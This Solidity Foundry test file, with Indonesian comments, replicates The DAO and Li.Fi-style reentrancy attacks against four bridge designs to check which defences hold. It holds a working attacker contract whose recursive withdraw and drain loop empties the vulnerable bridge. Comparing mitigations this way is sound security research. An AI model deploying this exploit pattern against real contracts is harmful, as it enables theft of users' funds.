// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";
import "../src/UnoptimizedBridge.sol";
import "../src/BridgeStaticOnly.sol";
import "../src/VictimBridge.sol";
import "../src/LightweightBridge.sol";
import "../src/MonitorMock.sol";

/**
 * @title CaseStudyAttacker
 * @dev Penyerang generik untuk replikasi studi kasus nyata:
 *  - The DAO (2016): recursive withdraw langsung (bubble revert) + drain loop
 *  - Cross-function: mencoba withdraw/deposit/swap selama callback withdraw
 *  - Li.Fi (2024-style): "call spray" fungsi kritis selama callback
 * Semua mode menelan kegagalan reentry (low-level call) kecuali mode DAO.
 */
contract CaseStudyAttacker {
    // Mode aksi selama callback withdraw
    uint8 public constant MODE_NONE = 0;
    uint8 public constant MODE_WITHDRAW_FULL = 1;   // tarik ulang kredit penuh
    uint8 public constant MODE_DEPOSIT = 2;         // setor selama callback
    uint8 public constant MODE_SWAP = 3;            // tukar selama callback
    uint8 public constant MODE_WITHDRAW_PARTIAL = 4;// tarik ulang sebagian
    uint8 public constant MODE_SPRAY = 5;           // semprot semua fungsi kritis

    UnoptimizedBridge public immutable bridgeA;
    BridgeStaticOnly  public immutable bridgeB;
    VictimBridge      public immutable bridgeC;
    LightweightBridge public immutable bridgeD;
    MonitorMock       public immutable monitor;

    uint8  public tier;        // 0=A, 1=B, 2=C, 3=D
    uint8  public mode;
    uint96 public reAmount;    // nilai reentry (withdraw)
    uint256 public maxReentry; // batas rekursi
    uint256 public daoMaxDepth;// batas kedalaman gaya The DAO (mode bubble)

    // Hasil observasi
    uint256 public reentryCount;
    bool    public reentryTried;
    bool    public reentryOk;
    bool    public daoActive;

    // Hasil spray (Li.Fi-style)
    bool public sprayWithdrawOk;
    bool public sprayDepositOk;
    bool public spraySwapOk;
    bool public sprayPauseOk;
    bool public sprayMonitorOk;

    uint256 public startBalance;

    constructor(address payable _a, address payable _b, address payable _c, address payable _d, address _monitor) {
        bridgeA = UnoptimizedBridge(_a);
        bridgeB = BridgeStaticOnly(_b);
        bridgeC = VictimBridge(_c);
        bridgeD = LightweightBridge(_d);
        monitor = MonitorMock(_monitor);
    }

    function configure(uint8 _tier, uint8 _mode, uint96 _reAmount, uint256 _maxReentry) external {
        tier = _tier;
        mode = _mode;
        reAmount = _reAmount;
        maxReentry = _maxReentry;
        reentryCount = 0;
        reentryTried = false;
        reentryOk = false;
        daoActive = false;
        sprayWithdrawOk = false;
        sprayDepositOk = false;
        spraySwapOk = false;
        sprayPauseOk = false;
        sprayMonitorOk = false;
    }

    function _bridge() public view returns (address) {
        if (tier == 0) return address(bridgeA);
        if (tier == 1) return address(bridgeB);
        if (tier == 2) return address(bridgeC);
        return address(bridgeD);
    }

    /// @dev Serangan gaya The DAO: deposit kecil lalu withdraw rekursif (bubble).
    function daoAttack(uint96 amount, uint256 depthCap) external payable {
        startBalance = address(this).balance; // termasuk msg.value (dana serangan)
        daoMaxDepth = depthCap;
        daoActive = true;
        reentryCount = 0;

        if (tier == 0) {
            bridgeA.deposit{value: msg.value}();
            bridgeA.withdraw(amount);
        } else if (tier == 1) {
            bridgeB.deposit{value: msg.value}();
            bridgeB.withdraw(amount);
        } else if (tier == 2) {
            bridgeC.deposit{value: msg.value}();
            bridgeC.withdraw(amount);
        } else {
            bridgeD.deposit{value: msg.value}();
            bridgeD.withdraw(amount);
        }
        daoActive = false;
    }

    /// @dev Setelah rekursi menciptakan underflow pada balance buku (Tier A),
    ///      loop tarik pakai sisa saldo virtual untuk menguras total bridge.
    function drainBridge(uint96 amount) external {
        require(tier == 0, "drain only for tier A");
        uint256 guard = 0;
        while (address(bridgeA).balance >= amount && guard < 64) {
            bridgeA.withdraw(amount);
            guard++;
        }
    }

    /// @dev Serangan standar: deposit lalu withdraw penuh (reentry ditelan).
    function standardAttack(uint96 amount) external payable {
        startBalance = address(this).balance; // termasuk msg.value (dana serangan)
        reentryCount = 0;
        if (tier == 0) {
            bridgeA.deposit{value: msg.value}();
            bridgeA.withdraw(amount);
        } else if (tier == 1) {
            bridgeB.deposit{value: msg.value}();
            bridgeB.withdraw(amount);
        } else if (tier == 2) {
            bridgeC.deposit{value: msg.value}();
            bridgeC.withdraw(amount);
        } else {
            bridgeD.deposit{value: msg.value}();
            bridgeD.withdraw(amount);
        }
    }

    /// @dev Keuntungan penyerang sejauh ini (ETH keluar - ETH masuk).
    function profit() public view returns (int256) {
        return int256(address(this).balance) - int256(startBalance);
    }

    receive() external payable {
        reentryTried = true;
        reentryCount++;

        // --- Mode The DAO: rekursi langsung, revert bubbles ke atas ---
        if (daoActive) {
            if (reentryCount < daoMaxDepth) {
                uint96 amt = reAmount == 0 ? 0 : reAmount;
                // caller sudah mengatur reAmount sebelum daoAttack
                if (tier == 0) bridgeA.withdraw(amt);
                else if (tier == 1) bridgeB.withdraw(amt);
                else if (tier == 2) bridgeC.withdraw(amt);
                else bridgeD.withdraw(amt);
            }
            return;
        }

        // --- Mode standar: reentry ditelan (low-level call) ---
        if (mode == MODE_NONE) return;
        if (reentryCount > maxReentry) return;

        address br = _bridge();

        if (mode == MODE_WITHDRAW_FULL || mode == MODE_WITHDRAW_PARTIAL) {
            if (tier == 0) {
                (reentryOk, ) = br.call(abi.encodeWithSignature("withdraw(uint256)", reAmount));
            } else {
                (reentryOk, ) = br.call(abi.encodeWithSignature("withdraw(uint96)", reAmount));
            }
            return;
        }

        if (mode == MODE_DEPOSIT) {
            (reentryOk, ) = br.call{value: 0.1 ether}(abi.encodeWithSignature("deposit()"));
            return;
        }

        if (mode == MODE_SWAP) {
            if (tier == 0) {
                (reentryOk, ) = br.call{value: 0.1 ether}(abi.encodeWithSignature("swapETHForTokens()"));
            } else {
                (reentryOk, ) = br.call{value: 0.1 ether}(
                    abi.encodeWithSignature("swapETHForTokens(uint96)", uint96(0))
                );
            }
            return;
        }

        if (mode == MODE_SPRAY) {
            if (tier == 0) {
                (sprayWithdrawOk, ) = br.call(abi.encodeWithSignature("withdraw(uint256)", reAmount));
            } else {
                (sprayWithdrawOk, ) = br.call(abi.encodeWithSignature("withdraw(uint96)", reAmount));
            }
            (sprayDepositOk, ) = br.call{value: 0.1 ether}(abi.encodeWithSignature("deposit()"));
            if (tier == 0) {
                (spraySwapOk, ) = br.call{value: 0.1 ether}(abi.encodeWithSignature("swapETHForTokens()"));
            } else {
                (spraySwapOk, ) = br.call{value: 0.1 ether}(
                    abi.encodeWithSignature("swapETHForTokens(uint96)", uint96(0))
                );
            }
            (sprayPauseOk, ) = br.call(abi.encodeWithSignature("pause()"));
            (sprayMonitorOk, ) = address(monitor).call(
                abi.encodeWithSignature("updateParameters(uint256,uint256)", uint256(1), uint256(1))
            );
        }
    }
}

/**
 * @title CaseStudyRealWorld
 * @dev Replikasi studi kasus serangan nyata pada keempat tier bridge:
 *  1. The DAO (2016)   -> drain rekursif pada Tier A (baseline rentan)
 *  2. Pola serupa      -> diblokir pada Tier B, C, D (profit <= 0)
 *  3. Cross-function   -> matriks withdraw/deposit/swap selama callback
 *  4. Li.Fi (2024)     -> call spray fungsi kritis selama callback
 */
contract CaseStudyRealWorld is Test {
    UnoptimizedBridge  unopt;
    BridgeStaticOnly   staticB;
    VictimBridge       victimC;
    LightweightBridge  lightD;
    MonitorMock        monitor;
    CaseStudyAttacker  attacker;

    address user1 = address(0xA11CE);
    address user2 = address(0xB0B);

    function setUp() public {
        monitor = new MonitorMock();
        unopt = new UnoptimizedBridge();
        staticB = new BridgeStaticOnly();
        victimC = new VictimBridge(address(monitor));
        monitor.registerRecorder(address(victimC));
        lightD = new LightweightBridge();

        // Dana pengguna "korban" sebagai likuiditas bridge
        vm.deal(user1, 100 ether);
        vm.deal(user2, 100 ether);

        vm.prank(user1);
        unopt.deposit{value: 5 ether}();
        vm.prank(user2);
        unopt.deposit{value: 5 ether}();

        vm.prank(user1);
        staticB.deposit{value: 5 ether}();
        vm.prank(user2);
        staticB.deposit{value: 5 ether}();

        vm.prank(user1);
        victimC.deposit{value: 5 ether}();
        vm.prank(user2);
        victimC.deposit{value: 5 ether}();

        vm.prank(user1);
        lightD.deposit{value: 5 ether}();
        vm.prank(user2);
        lightD.deposit{value: 5 ether}();

        attacker = new CaseStudyAttacker(
            payable(address(unopt)), payable(address(staticB)), payable(address(victimC)),
            payable(address(lightD)), address(monitor)
        );
        vm.deal(address(attacker), 20 ether);
    }

    // =========================================================
    // 1. THE DAO (2016) — drain rekursif pada Tier A
    // =========================================================
    function test_TheDAO2016_Drain_TierA_Succeeds() public {
        uint256 bridgeBefore = address(unopt).balance; // 10 ETH korban

        // Reentrancy gaya The DAO: deposit 1 ETH, lalu withdraw berulang
        // selama callback (revert bubbles = gaya asli DAO).
        attacker.configure(0, 0, uint96(1 ether), 0);
        attacker.daoAttack{value: 1 ether}(uint96(1 ether), 5);

        // Setelah rekursi menciptakan underflow saldo buku, agen menguras sisa.
        attacker.drainBridge(uint96(1 ether));

        uint256 bridgeAfter = address(unopt).balance;
        uint256 attackerGain = uint256(int256(attacker.profit()));

        // Klaim replikasi: bridge bisa DIKURAS TOTAL oleh penyerang modal kecil.
        assertEq(bridgeAfter, 0, "Tier A should be fully drained (The DAO pattern)");
        assertGt(attackerGain, 0, "Attacker should profit from The DAO pattern");
        // Keuntungan vs saldo awal = seluruh dana korban (deposit sendiri kembali).
        assertEq(attackerGain, bridgeBefore, "Attacker captures all bridge funds");
    }

    // =========================================================
    // 2. Pola The DAO yang sama pada Tier B, C, D — harus diblokir
    // =========================================================
    function test_SameAttack_Blocked_TierB_StaticCEI() public {
        uint256 bridgeBefore = address(staticB).balance; // 10 ETH

        attacker.configure(1, 1, uint96(1 ether), 3); // WITHDRAW_FULL, swallow
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));

        // Reentry dicoba tapi gagal; penyerang hanya membali-kan uangnya sendiri.
        assertTrue(attacker.reentryTried(), "Reentry should be attempted");
        assertFalse(attacker.reentryOk(), "Reentry withdraw must fail on Tier B");
        assertEq(uint256(int256(attacker.profit())), 0, "No profit on Tier B");
        assertEq(address(staticB).balance, bridgeBefore, "Bridge balance intact");
    }

    function test_SameAttack_Blocked_TierC_VictimEWS() public {
        uint256 bridgeBefore = address(victimC).balance;

        attacker.configure(2, 1, uint96(1 ether), 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));

        assertTrue(attacker.reentryTried(), "Reentry should be attempted");
        assertFalse(attacker.reentryOk(), "Reentry withdraw must fail on Tier C");
        assertEq(uint256(int256(attacker.profit())), 0, "No profit on Tier C");
        assertEq(address(victimC).balance, bridgeBefore, "Bridge balance intact");
    }

    function test_SameAttack_Blocked_TierD_Lightweight() public {
        uint256 bridgeBefore = address(lightD).balance;

        attacker.configure(3, 1, uint96(1 ether), 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));

        assertTrue(attacker.reentryTried(), "Reentry should be attempted");
        assertFalse(attacker.reentryOk(), "Reentry withdraw must fail on Tier D");
        assertEq(uint256(int256(attacker.profit())), 0, "No profit on Tier D");
        assertEq(address(lightD).balance, bridgeBefore, "Bridge balance intact");
    }

    // =========================================================
    // 3. CROSS-FUNCTION — matriks aksi selama callback withdraw
    //    (deposit / swap / withdraw-reentry per tier)
    // =========================================================
    function _tryMode(uint8 tier_, uint8 mode_, uint96 amount) internal returns (bool ok) {
        attacker.configure(tier_, mode_, amount, 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));
        ok = attacker.reentryOk();
    }

    function _rowWithdraw() internal {
        bool wA = _tryMode(0, 1, uint96(1 ether));
        bool wB = _tryMode(1, 1, uint96(1 ether));
        bool wC = _tryMode(2, 1, uint96(1 ether));
        bool wD = _tryMode(3, 1, uint96(1 ether));
        console.log(string.concat("withdraw    |    ", wA ? "YES" : "NO", " |    ", wB ? "YES" : "NO", " |    ", wC ? "YES" : "NO", " |    ", wD ? "YES" : "NO"));
        assertTrue(wA, "Tier A allows withdraw reentry (vulnerable)");
        assertFalse(wB, "Tier B blocks withdraw reentry via CEI");
        assertFalse(wC, "Tier C blocks withdraw reentry via CEI");
        assertFalse(wD, "Tier D blocks withdraw reentry via CEI");
    }

    function _rowDeposit() internal {
        bool dA = _tryMode(0, 2, uint96(1 ether));
        bool dB = _tryMode(1, 2, uint96(1 ether));
        bool dC = _tryMode(2, 2, uint96(1 ether));
        bool dD = _tryMode(3, 2, uint96(1 ether));
        console.log(string.concat("deposit     |    ", dA ? "YES" : "NO", " |    ", dB ? "YES" : "NO", " |    ", dC ? "YES" : "NO", " |    ", dD ? "YES" : "NO"));
        // Deposit selama callback diizinkan semua tier: tidak berbahaya,
        // hanya menambah dana penyerang sendiri (tanpa guard lintas fungsi).
        assertTrue(dA && dB && dC && dD, "Deposit during callback allowed on all tiers");
    }

    function _rowSwap() internal {
        bool sA = _tryMode(0, 3, uint96(1 ether));
        bool sB = _tryMode(1, 3, uint96(1 ether));
        bool sC = _tryMode(2, 3, uint96(1 ether));
        bool sD = _tryMode(3, 3, uint96(1 ether));
        console.log(string.concat("swap        |    ", sA ? "YES" : "NO", " |    ", sB ? "YES" : "NO", " |    ", sC ? "YES" : "NO", " |    ", sD ? "YES" : "NO"));
        // Swap selama callback: A/B mengizinkan (tanpa guard lintas fungsi),
        // C dan D memblokir via depth check EIP-1153 — pada C, checkAnomaly()
        // membaca callDepth dan menolak panggilan nested (depth >= 2).
        assertTrue(sA && sB, "Tier A/B allow swap during callback");
        assertFalse(sC, "Tier C blocks swap during callback (checkAnomaly callDepth)");
        assertFalse(sD, "Tier D blocks swap during callback (ReentrancyDetected)");
    }

    function test_CrossFunction_Matrix_4Tiers() public {
        console.log("=== CROSS-FUNCTION MATRIX (YES = panggilan reentry berhasil) ===");
        console.log("Action      | TierA | TierB | TierC | TierD");
        _rowWithdraw();
        _rowDeposit();
        _rowSwap();
    }

    function test_CrossFunction_Profit_OnlyTierA() public {
        // Profit: hanya Tier A yang menghasilkan keuntungan dari reentry withdraw.
        attacker.configure(0, 1, uint96(1 ether), 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));
        assertGt(uint256(int256(attacker.profit())), 0, "Tier A profiting from reentry");

        attacker.configure(1, 1, uint96(1 ether), 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));
        assertEq(uint256(int256(attacker.profit())), 0, "Tier B no profit");

        attacker.configure(2, 1, uint96(1 ether), 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));
        assertEq(uint256(int256(attacker.profit())), 0, "Tier C no profit");

        attacker.configure(3, 1, uint96(1 ether), 3);
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));
        assertEq(uint256(int256(attacker.profit())), 0, "Tier D no profit");
    }

    // =========================================================
    // 4. Tier D — depth check tertangkap khusus saat saldo masih ada
    //    (membuktikan guard EIP-1153, bukan sekadar CEI balance=0)
    // =========================================================
    function test_TierD_DepthGuard_PartialWithdrawReentry() public {
        // Penyerang punya kredit 2 ETH; menarik 1 ETH lalu mencoba tarik 1 ETH
        // lagi selama callback — saldo TERSISA sehingga lolos CEI,
        // tetap harus ditangkap oleh depth check TSTORE.
        attacker.configure(3, 4, uint96(1 ether), 1); // WITHDRAW_PARTIAL
        attacker.standardAttack{value: 2 ether}(uint96(1 ether));

        assertTrue(attacker.reentryTried(), "Reentry attempted");
        assertFalse(attacker.reentryOk(), "Tier D depth check must block partial reentry");
        // Sisa kredit 1 ETH masih tertahan (bukan profit); penyerang tidak
        // menarik lebih dari miliknya.
        assertLe(attacker.profit(), int256(0), "No profit");
    }

    // =========================================================
    // 5. LI.FI (2024) — call spray fungsi kritis selama callback
    //    (analog: penyerang menembakkan banyak calldata saat kontrol alur)
    // =========================================================
    function test_LiFiStyle_CallSpray_TierC() public {
        attacker.configure(2, 5, uint96(1 ether), 1); // SPRAY
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));

        console.log("=== LIFI-STYLE SPRAY TIER C ===");
        console.log(string.concat("withdraw=", attacker.sprayWithdrawOk() ? "YES" : "NO",
            " deposit=", attacker.sprayDepositOk() ? "YES" : "NO",
            " swap=", attacker.spraySwapOk() ? "YES" : "NO",
            " pause=", attacker.sprayPauseOk() ? "YES" : "NO",
            " monitor=", attacker.sprayMonitorOk() ? "YES" : "NO"));

        assertFalse(attacker.sprayWithdrawOk(), "C: withdraw spray blocked (CEI)");
        assertFalse(attacker.sprayPauseOk(), "C: pause spray blocked (onlyAdmin)");
        assertFalse(attacker.sprayMonitorOk(), "C: monitor param spray blocked (onlyAdmin)");
        assertFalse(attacker.spraySwapOk(), "C: swap spray blocked (checkAnomaly callDepth)");
        // Catatan: deposit tidak dicegah guard (hanya menambah dana penyerang sendiri).
        assertLe(attacker.profit(), int256(0), "No ETH profit from spray on C");
    }

    function test_LiFiStyle_CallSpray_TierD() public {
        attacker.configure(3, 5, uint96(1 ether), 1); // SPRAY
        attacker.standardAttack{value: 1 ether}(uint96(1 ether));

        console.log("=== LIFI-STYLE SPRAY TIER D ===");
        console.log(string.concat("withdraw=", attacker.sprayWithdrawOk() ? "YES" : "NO",
            " deposit=", attacker.sprayDepositOk() ? "YES" : "NO",
            " swap=", attacker.spraySwapOk() ? "YES" : "NO",
            " pause=", attacker.sprayPauseOk() ? "YES" : "NO",
            " monitor=", attacker.sprayMonitorOk() ? "YES" : "NO"));

        assertFalse(attacker.sprayWithdrawOk(), "D: withdraw spray blocked (CEI)");
        assertFalse(attacker.spraySwapOk(), "D: swap spray blocked (depth check)");
        assertFalse(attacker.sprayPauseOk(), "D: pause spray blocked (onlyAdmin)");
        assertFalse(attacker.sprayMonitorOk(), "N/A monitor params not exposed");
        assertLe(attacker.profit(), int256(0), "No ETH profit from spray on D");
    }
}
